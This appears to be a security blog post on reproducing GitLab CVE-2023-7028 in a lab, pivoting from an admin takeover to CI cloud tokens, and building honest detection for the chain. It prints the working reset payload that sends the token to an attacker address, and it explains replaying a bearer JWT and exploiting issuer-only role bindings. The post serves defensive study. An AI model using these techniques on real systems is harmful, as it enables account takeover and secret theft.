---
title: 'When the reset link goes to two places'
description: 'CVE-2023-7028 lets a password reset email go to an address you did not own. I fired it at my own GitLab, then followed it into the part that actually hurts: the CI job''s cloud token. Five reviewers took the detection apart afterwards.'
pubDate: 'Dec 8 2026'
heroImage: '../../assets/blog-placeholder-4.jpg'
---

There is a kind of bug that is embarrassing precisely because it is so simple. CVE-2023-7028 is one of those. GitLab's self-service password reset took the account's email address from the request. If you sent the address as a list instead of a single value, GitLab reset-mailed every address in the list. So you put the victim's address first and your own second, and the victim's reset link lands in your inbox.

No password needed. No interaction from the victim. CVSS 10.0, CWE-640 (weak password-recovery mechanism), in CISA's known-exploited catalogue, an exploit-prediction score around 95%. It affects GitLab 16.1 through 16.7 below the patch releases. I ran 16.7.0 in a lab and pointed it at itself.

The takeover is the opening, not the point. The point is what an admin account on a GitLab reaches, and in a modern setup that includes the thing I spent most of this build on: the short-lived cloud tokens that CI jobs mint without anyone storing a credential.

## The reset, start to finish

The whole exploit is a form post. Fetch the reset page for its CSRF token, then post the form with the email field sent twice:

```
user[email][]=opsadmin@lab.local
user[email][]=attacker@evil.lab
```

My lab has a mail catcher standing in for the mail server, so I can watch where the reset actually goes. One message comes out, addressed to both mailboxes, carrying one reset token. The attacker mailbox now holds a working link. Open it, set a new password, sign in as the admin. On a stock 16.7.0 that is the entire chain.

The control matters as much as the exploit. A normal reset — one recipient, the account's own address — produces a message to that address and nothing else. The lab checks both: the attacker mailbox gets a token on the two-recipient request, and gets nothing on the one-recipient request. If the second half ever failed, the "detection" would just be noticing that GitLab sends reset emails.

## The part that actually hurts

Here is the uncomfortable modern fact. CI pipelines don't hold cloud credentials any more, and that is a good thing. Instead, a job asks GitLab for a short-lived OpenID Connect token that says, in signed claims, which project and branch it belongs to. The cloud — a secrets engine, a cloud IAM role — is configured to trust GitLab as an identity provider and hand that job exactly one secret, for five minutes, with nothing stored anywhere.

I wired that up properly: a dedicated OpenBao with its JWT auth backend trusting my GitLab's issuer, a pipeline that mints a token with `aud` set to the engine, and a role bound to one project and its default branch. A legitimate job logs in and reads its one secret. No standing credential, exactly as intended.

Then I broke it two ways, because both are things people actually do.

**A role bound only on the issuer.** It is one line shorter to bind the trust to "any token from this GitLab" than to "tokens from this project, this branch". The shorter version is a disaster: I took a token minted by a completely unrelated project and read the first project's secret with it. The engine was happy — the issuer matched, the audience matched, and nothing else was checked. The bound role, asked the same thing, refused: the project claim didn't match. The lesson isn't "OIDC is unsafe". It's that the binding is the security, and the binding is the easy thing to get lazy about.

**The token is a bearer token.** It is a signed JWT. Whoever holds it can present it. I captured one a job had used and replayed it from a different machine; it logged in and read the secret, because it was a valid, unexpired token and that is all the engine checks. The only thing bounding that window is the token's own lifetime. That is the honest limit of the whole pattern, and I say so rather than pretend the engine can tell my replay from the real job.

The chain, end to end: reset-bomb an admin, sign in, reach the CI trust, pull a cloud secret. In the lab the secret is a read-only credential from an earlier build, so the takeover doesn't end at GitLab — it moves.

## Detecting it without lying about what I can see

Everything above ships to an on-prem Wazuh manager. The thing I kept reminding myself: a rate rule in a SIEM can't do this. It can't tell a project-bound role from an issuer-bound one, it can't tell my replay from a live pipeline, and it can't follow a reset email into a secret read ten minutes later. So the correlation lives in a small forwarder, and the manager gets already-decided events.

The forwarder reads three things it cannot write to: the mail catcher (did a reset go to more than one address?), OpenBao's audit log (which role, from where, accepted or refused?), and GitLab's request log (did an admin just sign in?). The rules that matter:

- a reset delivered to a second recipient — the CVE — fires high on its own;
- an admin sign-in *while a reset-multi for an admin is still inside the window* is the takeover, not a routine login;
- an issuer-only-role login, and a token used from anywhere but the runner, each fire on their own;
- a secret read *during* an active takeover is the chain, and it fires loudest.

One thing I want to be precise about, because it surprised me. OpenBao hashes the error text in its audit log. So when a login is refused, the log tells me it was refused but not why — a forged signature and a wrong-claims rejection look identical from the outside. I could not separate "forged token" from "wrong project" at the SIEM, so I stopped pretending to and collapsed them into one "refused" signal. An honest gap beats a rule that claims a distinction it can't make.

## What five reviewers did to it

Before I called this done, five reviewers went at it from five angles. None of them rubber-stamped it, and the sharpest findings were about my *tests*, not my attack.

One reviewer only read the acceptance checks and asked, of each, whether it could pass while the thing it claims was false. Three could. My control for the CVE fired a reset to a single recipient and then checked that a *different, made-up* address had received nothing — which it never could have, because I never put that address on anything. The check would have printed "control holds" even if single-recipient resets leaked to the whole world. My replay check claimed OpenBao "enforces expiry with no leeway" and proved it by reading a config value and confirming a token string was non-empty: a tautology. And my forged-token check set its "alert fired" field to a literal copy of its "was refused" field, and used a different rule as its positive control than the one it was testing. All three are now real: the control proves the owner receives a one-recipient message and nothing fans out; the replay check measures only what it can actually observe — the token is accepted on replay, its lifetime is a measured number, a broken signature is refused — and drops the expiry claim it couldn't back; and the forged-token check reads the refusal out of OpenBao's own response and proves the detection rule with a known-bad line fed to the log tester.

A second reviewer went after detection coverage and found the chain's weakest link: I was only treating one hardcoded secret path as a disclosure, so an attacker who pivoted to any *other* secret would read it in silence, and the end-to-end alert would never fire. That is fixed — any secret read by a federated token now counts. The same reviewer pointed out that I only see the takeover if it goes through the email-and-web-login path; a takeover driven by a personal access token, the API, or the admin UI's own reset-link (which sends no email) is invisible to me, because I don't read GitLab's audit log. I didn't paper over that. It's a documented gap.

A third checked the protocol claims and caught me overstating two of them. "A role bound only on the issuer lets any token in" is wrong: it still checks the signature, the issuer, and the audience — the one thing it drops is the project binding, so it accepts any *project's* token for this GitLab, not any token at all. And what I was calling "replay detection" is really an identity check on the source address — a bearer JWT has no single-use, so I can't tell first use from reuse; what I can see is a bound token turning up somewhere the pipeline isn't. Both are now described the way they actually work.

The last two took the forwarder apart. One malformed log line could crash it, and it would come back up blind to anything written while it was down; a single container restart could make it emit one alert every few seconds forever. It now guards every event, announces its own restarts, and reports a feed going down once and then on a timer. And the token the CI job captured was sitting in a world-readable directory for an hour — flagged, and noted alongside the other lab-only shortcuts in the repo, because a lab that pretends it is production-hardened teaches the wrong lesson.

That is the part worth keeping. The attack took an evening. Making the thing that *watches* the attack tell the truth took the review.

## Running it

The lab is one script up, one script to load the rules, and a check per claim. The GitLab is a vulnerable version on purpose, bound to localhost, full of throwaway accounts; the repository has the rules, the forwarder, the exploit and the acceptance ledger, and no credentials. Link below.

The reset bug is two years patched. The shape of the second half is not going anywhere: more identity, more short-lived tokens, more trust configured in one line that should have been two. The detections that will matter are the ones that watch the trust, not the ones that count failed logins.
